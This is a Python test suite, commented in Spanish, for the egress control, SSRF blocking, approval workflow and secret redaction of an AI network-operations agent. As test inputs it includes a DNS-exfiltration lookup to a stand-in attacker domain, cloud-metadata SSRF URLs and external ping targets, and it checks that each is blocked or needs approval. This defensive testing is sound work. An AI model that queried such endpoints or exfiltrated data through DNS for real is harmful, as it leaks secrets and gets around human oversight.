"""Pruebas del control de salida (egress), SSRF y restauración segura de secretos en el agente.

Ejecutar:  python tests/test_security.py
No usa la API real de Claude ni equipos reales: las herramientas se llaman directamente.
"""

import json
import os
import sys
import tempfile
import threading
import time

from cryptography.fernet import Fernet  # noqa: E402

os.environ["DATA_DIR"] = tempfile.mkdtemp()
os.environ["SECRET_KEY"] = Fernet.generate_key().decode()
os.environ["AUDIT_STDOUT"] = "false"
os.environ["ALLOWED_NETWORKS"] = "192.168.0.0/16,10.0.0.0/8"
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from app import approvals, db, devices  # noqa: E402
from app.agent import ChatSession  # noqa: E402
from app.tools import network, safety  # noqa: E402

db.init_db()
db.save_device({"name": "router-core", "host": "10.0.0.1", "port": 22, "vendor": "cisco_ios",
                "username": "u", "password": "p"})


def tool(session, name):
    return next(t for t in session.tools if t.name == name)


class AutoAnswer:
    """Responde automáticamente las tarjetas de aprobación y recuerda cuáles aparecieron."""

    def __init__(self, session, approve: bool):
        self.session, self.approve, self.seen = session, approve, []
        threading.Thread(target=self._loop, daemon=True).start()

    def _loop(self):
        while True:
            while not self.session.events.empty():
                ev = self.session.events.get()
                if ev["type"] == "approval":
                    self.seen.append(ev)
                    # Egress lo decide quien preguntó; un cambio de configuración, OTRA persona (cuatro ojos).
                    decider, role = (self.session.user, "operator") if ev["kind"] == "egress" else ("otra-persona", "admin")
                    approvals.decide(ev["id"], decider, role, self.approve)
            time.sleep(0.02)


def call(t, **kwargs):
    try:
        return True, t.call(kwargs)
    except Exception as e:
        return False, str(e)


# Las herramientas reales se sustituyen para no generar tráfico.
network.ping_host.func = network.ping_host._func_with_validate = lambda host, count=4: f"Reply from {host}"
network.check_http.func = network.check_http._func_with_validate = lambda url: f"{url} -> HTTP 200"
network.dns_lookup.func = network.dns_lookup._func_with_validate = lambda name, record_type="A", nameserver="": f"A {name}"


def test_classify():
    inv = {"10.0.0.1"}
    cases = {
        "169.254.169.254": "blocked", "metadata.google.internal": "blocked", "100.100.100.200": "blocked",
        "224.0.0.1": "blocked", "10.0.0.1": "internal", "192.168.2.1": "internal", "router.local": "internal",
        "fileserver": "internal", "8.8.8.8": "allowlisted", "1.1.1.1": "allowlisted", "203.0.113.77": "internal",
        "187.141.33.1": "external", "evil-exfil.example.com": "external", "google.com": "external",
    }
    for value, expected in cases.items():
        got = safety.classify(value, inv).status
        assert got == expected, f"{value}: esperado {expected}, obtuve {got}"
    assert safety.classify("127.0.0.1", allow_loopback=False).status == "blocked"


def test_allowlisted_needs_no_approval():
    s = ChatSession("tester")
    a = AutoAnswer(s, approve=False)
    ok, out = call(tool(s, "ping_host"), host="8.8.8.8", count=1)
    assert ok and "Reply from 8.8.8.8" in out and not a.seen


def test_external_requires_approval_and_rejection_blocks():
    s = ChatSession("tester")
    a = AutoAnswer(s, approve=False)
    ok, out = call(tool(s, "ping_host"), host="187.141.33.1", count=1)
    assert not ok and "NO autorizó" in out, out
    assert a.seen and a.seen[0]["kind"] == "egress" and a.seen[0]["destination"] == "187.141.33.1"


def test_external_approved_once_per_session():
    s = ChatSession("tester")
    a = AutoAnswer(s, approve=True)
    assert call(tool(s, "ping_host"), host="187.141.33.1", count=1)[0]
    assert call(tool(s, "ping_host"), host="187.141.33.1", count=1)[0]
    assert len(a.seen) == 1, "debería pedir aprobación solo la primera vez"


def test_dns_exfil_domain_needs_approval():
    s = ChatSession("tester")
    a = AutoAnswer(s, approve=False)
    ok, out = call(tool(s, "dns_lookup"), name="c2VjcmV0b3M.attacker-domain.example", record_type="TXT")
    assert not ok and a.seen, "un dominio externo desconocido no debe consultarse sin aprobación"
    ok, out = call(tool(s, "dns_lookup"), name="router.local", record_type="A", nameserver="45.33.32.156")
    assert not ok, "un servidor DNS externo no aprobado debe bloquearse"


def test_ssrf_metadata_always_blocked():
    s = ChatSession("tester")
    a = AutoAnswer(s, approve=True)  # aunque el usuario aprobara todo
    for url in ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/", "http://127.0.0.1:8080/"]:
        ok, out = call(tool(s, "check_http"), url=url)
        assert not ok and "bloqueado" in out.lower(), f"{url}: {out}"
    assert not a.seen, "los destinos bloqueados no deben ni siquiera pedir aprobación"


def test_check_http_does_not_follow_redirects():
    import inspect
    src = inspect.getsource(network._NoRedirect)
    assert "return None" in src


def test_tool_calls_are_audited():
    s = ChatSession("auditor")
    AutoAnswer(s, approve=False)
    call(tool(s, "ping_host"), host="8.8.8.8", count=1)
    entries = devices.read_audit()
    assert any(e["user"] == "auditor" and e["action"] == "herramienta:ping_host" for e in entries)


def test_secret_cannot_be_moved_to_visible_field():
    s = ChatSession("tester")
    a = AutoAnswer(s, approve=True)
    s.redactor.redact("snmp-server community Rw-S3cret RW")  # la IA vio [SECRETO#1]
    applied = {}
    def fake_apply(name, lines, save, user, audit_lines=None, approved_by=""):
        applied.update(lines=lines, approved_by=approved_by)
        return "ok"
    devices.apply_config = fake_apply
    ok, out = call(tool(s, "apply_config"), device="router-core",
                   config_lines=["interface Gi0/1", " description [SECRETO#1]"], save=False, reason="x")
    assert not ok and "Bloqueado" in out and not a.seen and "lines" not in applied, out
    ok, out = call(tool(s, "apply_config"), device="router-core",
                   config_lines=["snmp-server community [SECRETO#1] RO 10"], save=False, reason="x")
    assert ok and applied["lines"] == ["snmp-server community Rw-S3cret RO 10"], (ok, out, applied)
    assert applied["approved_by"] == "otra-persona", "debe registrarse quién aprobó el cambio"
    assert "Rw-S3cret" not in json.dumps(a.seen), "la tarjeta de aprobación no debe mostrar el secreto"
    card = a.seen[-1]
    assert card["validation"] is True and "revert timer" in card["revert"], card  # cisco_ios: verificación + reversión


def test_device_probe_target_parsing():
    from app.agent import _device_probe_targets
    cases = {
        "ping 8.8.8.8": ["8.8.8.8"], "ping vrf MGMT 187.141.33.1 source Gi0/0": ["187.141.33.1"],
        "ping ip 1.2.3.4 repeat 5": ["1.2.3.4"], "traceroute evil.example.com": ["evil.example.com"],
        "execute ping 9.9.9.9": ["9.9.9.9"], "/ping 4.4.4.4 count=3": ["4.4.4.4"],
        "/ping address=5.5.5.5 count=3": ["5.5.5.5"], "show ip route": [], "ping": [],
        "ping 10.0.0.5 routing-instance INET count 5": ["10.0.0.5"], "tracert 203.0.113.9": ["203.0.113.9"],
    }
    for cmd, expected in cases.items():
        assert _device_probe_targets([cmd]) == expected, (cmd, _device_probe_targets([cmd]))


def test_device_ping_goes_through_egress_control():
    s = ChatSession("tester")
    a = AutoAnswer(s, approve=False)
    called = []
    original = devices.run_show_commands
    devices.run_show_commands = lambda *args, **kw: called.append(args) or "!!!!!"
    try:
        ok, out = call(tool(s, "run_show_commands"), device="router-core", commands=["ping 187.141.33.1"])
        assert not ok and "NO autorizó" in out and called == [], (out, called)
        assert a.seen and a.seen[0]["destination"] == "187.141.33.1"
        ok, out = call(tool(s, "run_show_commands"), device="router-core", commands=["ping 169.254.169.254"])
        assert not ok and "bloqueado" in out.lower(), out
        ok, out = call(tool(s, "run_show_commands"), device="router-core", commands=["ping 10.0.0.9", "ping 8.8.8.8"])
        assert ok and len(called) == 1, "red interna y destinos de la lista permitida no piden aprobación"
    finally:
        devices.run_show_commands = original


if __name__ == "__main__":
    import traceback

    ok = True
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print(f"OK    {name}")
            except Exception:
                ok = False
                print(f"FALLA {name}")
                traceback.print_exc()
    sys.exit(0 if ok else 1)
